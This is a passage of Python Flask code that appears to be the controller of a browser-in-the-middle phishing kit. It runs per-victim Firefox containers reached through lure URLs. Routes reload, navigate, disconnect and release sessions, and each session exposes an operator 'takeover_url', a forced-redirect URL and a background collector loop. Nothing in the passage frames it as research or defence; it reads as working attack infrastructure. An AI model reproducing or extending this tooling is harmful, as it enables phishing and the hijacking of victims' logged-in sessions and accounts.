        return jsonify({"error": "bad url"}), 400
    try:
        res = docker("exec", s["name"], "env", f"NAV_URL={url}", f"NAV_HOST={host}",
                     "python3", "-c", HARNESS_NAV, check=False, timeout=30)
        return jsonify({"ok": True, "result": (res.stdout or "").strip()})
    except Exception as e:
        return jsonify({"error": str(e)}), 503


@app.route("/api/sessions/<session_id>/reload", methods=["POST"])
@require_api_key
def reload_session(session_id):
    """Reload the container's page at the target (picks up landing changes)."""
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    if not _container_running(s["name"]):
        return jsonify({"error": "container not running"}), 409
    _reload_firefox(s["name"], s["target"])
    return jsonify({"status": "reloaded", "session_id": session_id})


@app.route("/api/sessions/<session_id>/disconnect", methods=["POST"])
@require_api_key
def disconnect_session(session_id):
    s = _load_state()["sessions"].get(session_id)
    if not s:
        return jsonify({"error": "not found"}), 404
    _do_disconnect(s)
    return jsonify({"status": "disconnected", "session_id": session_id,
                    "takeover_url": _public_session(s)["takeover_url"]})


@app.route("/api/sessions/<session_id>/release", methods=["POST"])
@require_api_key
def release_session(session_id):
    with _lock:
        state = _load_state()
        s = state["sessions"].get(session_id)
        if not s:
            return jsonify({"error": "not found"}), 404
        docker("rm", "-f", s["name"], check=False)
        _remove_session_routing(s["slug"])
        _cache_drop(session_id)
        s["status"] = "released"
        s["released"] = datetime.now(timezone.utc).isoformat()
        _save_state(state)
        log(f"session {session_id} released")
        return jsonify({"status": "released", "session_id": session_id})


def _public_session(s):
    return {
        "running": _container_running(s["name"]),
        "name": s["name"],
        "token": s.get("token", ""),
        "session_id": s["session_id"],
        "lure_id": s["lure_id"],
        "status": s["status"],
        "url": f"{SCHEME}://{DOMAIN}/s/{s['slug']}",
        "target": s["target"],
        "takeover_url": (f"{SCHEME}://{DOMAIN}/t/{s['takeover_token']}"
                         if s.get("takeover_token") else ""),
        "force_redirect_url": s.get("force_redirect_url", ""),
        "created": s["created"],
        "released": s.get("released"),
    }


if __name__ == "__main__":
    log(f"controller starting; api_key={API_KEY}")
    log(f"public scheme={SCHEME} domain={DOMAIN}; images={VNC_IMAGE}/{PROXY_IMAGE}")
    try:
        ensure_proxy()
    except Exception as e:
        log(f"proxy init failed: {e}")
    for _s in _load_state()["sessions"].values():
        if _s.get("status") == "active":
            _stagger(_s["session_id"])
            try:
                if _container_running(_s["name"]):
                    _install_session_routing(_s)
                    _ensure_harness(_s["name"])
            except Exception:
                pass
    threading.Thread(target=_collector_loop, daemon=True).start()
    app.run(host=HOST, port=PORT, threaded=True)
